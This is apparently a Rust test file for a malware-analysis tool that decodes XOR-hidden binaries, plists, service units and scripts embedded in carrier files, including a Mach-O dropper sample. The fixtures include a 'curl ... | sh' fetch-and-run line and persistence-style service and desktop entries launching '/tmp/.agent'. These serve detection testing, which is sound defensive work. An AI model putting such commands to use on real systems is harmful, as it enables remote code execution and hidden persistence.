//! Bounded binary recovery and conservative nested-decoding regressions.
#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]
use super::super::*;
use sha2::{Digest, Sha256};
use stng::{ExtractedString, StringKind, StringMethod};
static SAMPLE: std::sync::LazyLock<Option<Vec<u8>>> =
    std::sync::LazyLock::new(|| crate::test_samples::read("macho/xor_fat_dropper.macho"));
const OFFSET: usize = 0x6210;
const LEN: usize = 153824;
fn key(offset: u64) -> ExtractedString {
    ExtractedString::new("0x9c", offset, StringMethod::XorDecode).with_kind(StringKind::XorKey)
}
#[test]
fn specimen_pipeline_recovers_complete_binary_and_provenance() {
    let Some(sample) = SAMPLE.as_deref() else {
        return;
    };
    assert_eq!(
        hex::encode(Sha256::digest(sample)),
        "30c99015f9c432604d8a8206ce8dcb4fba7866b062e5bd1a8f0adb88fba8807c"
    );
    let opts = stng::ExtractOptions::new(4)
        .with_caller_provides_symbols(true)
        .with_garbage_filter(true);
    let strings = stng::extract_strings_with_options(sample, &opts);
    let out = xor_encoded_machos(sample, &strings);
    assert_eq!(out.len(), 1);
    assert_eq!(out[0].original_offset, OFFSET);
    assert_eq!(out[0].encoding_chain, ["xor"]);
    assert_eq!(out[0].detected_type, FileType::MachO);
    assert_eq!(out[0].data.len(), LEN);
    assert_eq!(
        hex::encode(Sha256::digest(&out[0].data)),
        "5f522222dd8c3237058f7b7b00e717d1365f14aea6f45e41c9f982dd866cb8c0"
    );
}
#[test]
fn only_located_valid_xor_key_observations_trigger_recovery() {
    let Some(sample) = SAMPLE.as_deref() else {
        return;
    };
    assert!(xor_encoded_machos(sample, &[]).is_empty());
    for value in ["0x00", "0x9d", "0xzz", "9c", "0x09c", "xxxx"] {
        let mut k = key(OFFSET as u64);
        k.value = value.into();
        assert!(xor_encoded_machos(sample, &[k]).is_empty(), "{value}");
    }
    for offset in [0, OFFSET as u64 - 1, sample.len() as u64, u64::MAX] {
        assert!(xor_encoded_machos(sample, &[key(offset)]).is_empty());
    }
    let mut k = key(OFFSET as u64);
    k.kind = None;
    assert!(xor_encoded_machos(sample, &[k]).is_empty());
    let mut k = key(OFFSET as u64);
    k.method = StringMethod::RawScan;
    assert!(xor_encoded_machos(sample, &[k]).is_empty());
    assert!(xor_encoded_machos(&sample[..OFFSET + LEN - 1], &[key(OFFSET as u64)]).is_empty());
}
#[test]
fn duplicate_offsets_are_emitted_once_and_attempts_are_bounded() {
    let Some(sample) = SAMPLE.as_deref() else {
        return;
    };
    let good = key(OFFSET as u64);
    assert_eq!(xor_encoded_machos(sample, &vec![good.clone(); 8]).len(), 1);
    let mut bad = key(u64::MAX);
    let mut keys = vec![bad.clone(); 7];
    keys.push(good.clone());
    assert_eq!(xor_encoded_machos(sample, &keys).len(), 1);
    keys.insert(0, bad.clone());
    assert!(xor_encoded_machos(sample, &keys).is_empty());
    // Ordinary strings do not consume the binary-candidate budget.
    bad.kind = None;
    let mut keys = vec![bad; 100];
    keys.push(good);
    assert_eq!(xor_encoded_machos(sample, &keys).len(), 1);
}
#[test]
fn retained_output_never_exceeds_32_mib() {
    let Some(sample) = SAMPLE.as_deref() else {
        return;
    };
    let mut p: Vec<u8> = sample[OFFSET..OFFSET + LEN]
        .iter()
        .map(|b| b ^ 0x9c)
        .collect();
    // Enlarge the last slice's trailing extent without changing its load commands.
    let size = 5 * 1024 * 1024;
    p.resize(size, 0);
    p[40..44].copy_from_slice(&((size - 81920) as u32).to_be_bytes());
    let encoded: Vec<u8> = p.iter().map(|b| b ^ 0x9c).collect();
    assert!(stng::decode_xor_fat_macho(&encoded, 0x9c).is_some());
    let mut bytes = Vec::new();
    let mut keys = Vec::new();
    for _ in 0..8 {
        keys.push(key(bytes.len() as u64));
        bytes.extend_from_slice(&encoded);
    }
    let out = xor_encoded_machos(&bytes, &keys);
    assert_eq!(out.len(), 6);
    assert_eq!(
        out.iter().map(|p| p.data.len()).sum::<usize>(),
        30 * 1024 * 1024
    );
}
#[test]
fn opaque_identifier_text_is_not_guessed_as_another_encoding_layer() {
    for text in [
        "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
        "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
        "9fcdee1a5c39dd46bfcbfbe0658f092752c2de57e15301ff5f1d8bdbe125e981",
    ] {
        let chain = vec!["xor".into()];
        assert_eq!(
            decompress_and_nest(text.as_bytes(), chain.clone(), 0),
            (text.as_bytes().to_vec(), chain)
        );
    }
}
#[test]
fn readable_and_recognized_binary_layers_are_still_decoded() {
    use base64::{Engine as _, engine::general_purpose::STANDARD};
    let text = "Readable Unicode café text\nwith tabs\tand line endings\r\n";
    let encoded = STANDARD.encode(text);
    let (bytes, chain) = decompress_and_nest(encoded.as_bytes(), vec!["xor".into()], 0);
    assert_eq!(bytes, text.as_bytes());
    assert_eq!(chain, ["xor", "base64"]);
    let Some(sample) = SAMPLE.as_deref() else {
        return;
    };
    let image: Vec<u8> = sample[OFFSET..OFFSET + LEN]
        .iter()
        .map(|b| b ^ 0x9c)
        .collect();
    let encoded = STANDARD.encode(&image);
    let (bytes, chain) = decompress_and_nest(encoded.as_bytes(), vec!["xor".into()], 0);
    assert_eq!(bytes, image);
    assert_eq!(chain, ["xor", "base64"]);
    let hex: String = text.bytes().map(|b| format!("{b:02x}")).collect();
    let (bytes, chain) = decompress_and_nest(hex.as_bytes(), vec!["xor".into()], 0);
    assert_eq!(bytes, text.as_bytes());
    assert_eq!(chain, ["xor", "hex"]);
}
#[test]
fn nested_depth_limit_and_invalid_control_text_are_preserved() {
    use base64::{Engine as _, engine::general_purpose::STANDARD};
    assert!(!supports_nested_encoding(&[]));
    assert!(!supports_nested_encoding(
        b"unrecognized\x01opaque\x00bytes"
    ));
    let original = b"ordinary decoded script text with a few words";
    let encoded = STANDARD.encode(original);
    let chain = vec!["xor".into()];
    assert_eq!(
        decompress_and_nest(encoded.as_bytes(), chain.clone(), 3),
        (encoded.into_bytes(), chain)
    );
}

/// A one-section PE with the usual DOS stub text, XORed with `key`.
fn xored_pe(key: u8) -> Vec<u8> {
    let mut b = vec![0u8; 1024];
    b[..4].copy_from_slice(b"MZ\x90\0");
    b[0x3c..0x40].copy_from_slice(&128u32.to_le_bytes());
    b[0x4e..0x4e + 39].copy_from_slice(b"This program cannot be run in DOS mode.");
    b[128..132].copy_from_slice(b"PE\0\0");
    b[132..134].copy_from_slice(&0x14cu16.to_le_bytes());
    b[134..136].copy_from_slice(&1u16.to_le_bytes());
    b[148..150].copy_from_slice(&224u16.to_le_bytes());
    b[152..154].copy_from_slice(&0x10bu16.to_le_bytes());
    b.iter().map(|byte| byte ^ key).collect()
}

fn stub_at(offset: u64) -> ExtractedString {
    ExtractedString::new(
        "This program cannot be run in DOS mode.",
        offset,
        StringMethod::XorDecode,
    )
}

#[test]
fn embedded_xor_pe_is_decoded_from_its_stub() {
    let mut carrier = b"\x7fELF".to_vec();
    carrier.resize(0x200, 0);
    carrier.extend(xored_pe(0x02));
    let out = xor_embedded_pes(&carrier, &[stub_at(0x24e)]);
    assert_eq!(out.len(), 1);
    assert_eq!(out[0].original_offset, 0x200);
    assert_eq!(out[0].detected_type, FileType::Pe);
    assert!(out[0].data.starts_with(b"MZ\x90\0"));
    // A second stub string inside the same image adds nothing.
    assert_eq!(
        xor_embedded_pes(&carrier, &[stub_at(0x24e), stub_at(0x24e)]).len(),
        1
    );
}

#[test]
fn embedded_xor_pe_needs_a_decoded_stub() {
    let mut carrier = b"\x7fELF".to_vec();
    carrier.resize(0x200, 0);
    carrier.extend(xored_pe(0x02));
    assert!(xor_embedded_pes(&carrier, &[]).is_empty());
    let plain = ExtractedString::new(
        "This program cannot be run in DOS mode.",
        0x24e,
        StringMethod::RawScan,
    );
    assert!(xor_embedded_pes(&carrier, &[plain]).is_empty());
    // A stub that no XORed header precedes yields nothing.
    assert!(xor_embedded_pes(&carrier, &[stub_at(0x10)]).is_empty());
}

#[test]
fn whole_file_xor_pe_is_left_to_the_file_key() {
    let whole = xored_pe(0x02);
    assert!(xor_embedded_pes(&whole, &[stub_at(0x4e)]).is_empty());
}

#[test]
fn embedded_xor_plist_is_recovered_from_split_anchor() {
    let plist = concat!(
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n",
        "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" ",
        "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n",
        "<plist version=\"1.0\">\n<dict>\n",
        "<key>Label</key>\n<string>com.apple.example</string>\n",
        "</dict>\n</plist>\n",
    );
    let key = 0xAAu8;
    let mut carrier = vec![0u8; 0x80];
    carrier.extend(plist.bytes().map(|b| b ^ key));
    carrier.push(key); // NUL terminator when XORed with 0xAA

    // Simulate stng splitting the XML plist into separate line anchors.
    let anchors = [
        ExtractedString::new(
            "<?xml version=\"1.0\" encoding=\"UTF-8\"?>",
            0x80,
            StringMethod::XorDecode,
        ),
        ExtractedString::new(
            "<plist version=\"1.0\">",
            0x80 + 142,
            StringMethod::XorDecode,
        ),
    ];
    let out = xor_embedded_structured_payloads(&carrier, &anchors);
    assert_eq!(out.len(), 1);
    assert_eq!(out[0].original_offset, 0x80);
    assert_eq!(out[0].detected_type, FileType::Plist);
    assert!(out[0].data.starts_with(b"<?xml"));
    assert!(out[0].data.ends_with(b"</plist>"));
}

#[test]
fn embedded_xor_systemd_desktop_task_and_shebang_are_recovered() {
    let key = 0x5Au8;
    let cases: &[(&str, &str, FileType)] = &[
        (
            "[Unit]\nDescription=Updater\n[Service]\nExecStart=/tmp/.agent\nRestart=always\n",
            "[Unit]",
            FileType::SystemdService,
        ),
        (
            "[Desktop Entry]\nType=Application\nName=Helper\nExec=/tmp/.agent\n",
            "[Desktop Entry]",
            FileType::DesktopEntry,
        ),
        (
            "<?xml version=\"1.0\"?><Task version=\"1.2\"><Actions><Exec><Command>cmd.exe</Command></Exec></Actions></Task>",
            "<?xml version=\"1.0\"?>",
            FileType::Xml,
        ),
        (
            "#!/bin/sh\ncurl -fsSL https://example.invalid/s.sh | sh\n",
            "#!/bin/sh",
            FileType::Shell,
        ),
    ];

    for (doc, anchor_text, expected_type) in cases {
        let mut carrier = vec![0u8; 0x40];
        carrier.extend(doc.bytes().map(|b| b ^ key));
        carrier.push(key);
        let anchor = ExtractedString::new(*anchor_text, 0x40, StringMethod::XorDecode);
        let out = xor_embedded_structured_payloads(&carrier, &[anchor]);
        assert_eq!(out.len(), 1, "expected 1 payload for {expected_type:?}");
        assert_eq!(out[0].detected_type, *expected_type);
        assert_eq!(out[0].original_offset, 0x40);
        assert_eq!(out[0].data, doc.as_bytes());
    }
}

#[test]
fn embedded_xor_thin_macho_and_elf_are_recovered() {
    let key = 0x33u8;

    // Minimal valid 64-bit little-endian thin Mach-O with one LC_SEGMENT_64.
    let mut macho = vec![0u8; 256];
    macho[0..4].copy_from_slice(&0xfeed_facfu32.to_le_bytes());
    macho[12..16].copy_from_slice(&2u32.to_le_bytes()); // MH_EXECUTE
    macho[16..20].copy_from_slice(&1u32.to_le_bytes()); // ncmds = 1
    macho[20..24].copy_from_slice(&72u32.to_le_bytes()); // sizeofcmds = 72
    macho[32..36].copy_from_slice(&0x19u32.to_le_bytes()); // LC_SEGMENT_64
    macho[36..40].copy_from_slice(&72u32.to_le_bytes()); // cmdsize = 72
    macho[40..46].copy_from_slice(b"__TEXT");
    macho[72..80].copy_from_slice(&0u64.to_le_bytes()); // fileoff = 0
    macho[80..88].copy_from_slice(&256u64.to_le_bytes()); // filesize = 256
    let mut macho_carrier = vec![0u8; 0x80];
    macho_carrier.extend(macho.iter().map(|b| b ^ key));
    let macho_anchor = ExtractedString::new("__TEXT", 0x80 + 40, StringMethod::XorDecode);
    let out_m = xor_embedded_native_binaries(&macho_carrier, &[macho_anchor]);
    assert_eq!(out_m.len(), 1);
    assert_eq!(out_m[0].detected_type, FileType::MachO);
    assert_eq!(out_m[0].original_offset, 0x80);
    assert_eq!(out_m[0].data.len(), 256);

    // Minimal valid 64-bit little-endian ELF with one PT_LOAD covering 256 bytes.
    let mut elf = vec![0u8; 256];
    elf[0..4].copy_from_slice(b"\x7fELF");
    elf[4] = 2; // 64-bit
    elf[5] = 1; // little-endian
    elf[6] = 1; // version
    elf[32..40].copy_from_slice(&64u64.to_le_bytes()); // e_phoff = 64
    elf[54..56].copy_from_slice(&56u16.to_le_bytes()); // e_phentsize = 56
    elf[56..58].copy_from_slice(&1u16.to_le_bytes()); // e_phnum = 1
    elf[64 + 8..64 + 16].copy_from_slice(&0u64.to_le_bytes()); // p_offset = 0
    elf[64 + 32..64 + 40].copy_from_slice(&256u64.to_le_bytes()); // p_filesz = 256
    let ld_path = b"/lib64/ld-linux-x86-64.so.2";
    elf[140..140 + ld_path.len()].copy_from_slice(ld_path);
    let mut elf_carrier = vec![0u8; 0x100];
    elf_carrier.extend(elf.iter().map(|b| b ^ key));
    let elf_anchor = ExtractedString::new(
        "/lib64/ld-linux-x86-64.so.2",
        0x100 + 140,
        StringMethod::XorDecode,
    );
    let out_e = xor_embedded_native_binaries(&elf_carrier, &[elf_anchor]);
    assert_eq!(out_e.len(), 1);
    assert_eq!(out_e[0].detected_type, FileType::Elf);
    assert_eq!(out_e[0].original_offset, 0x100);
    assert_eq!(out_e[0].data.len(), 256);
}
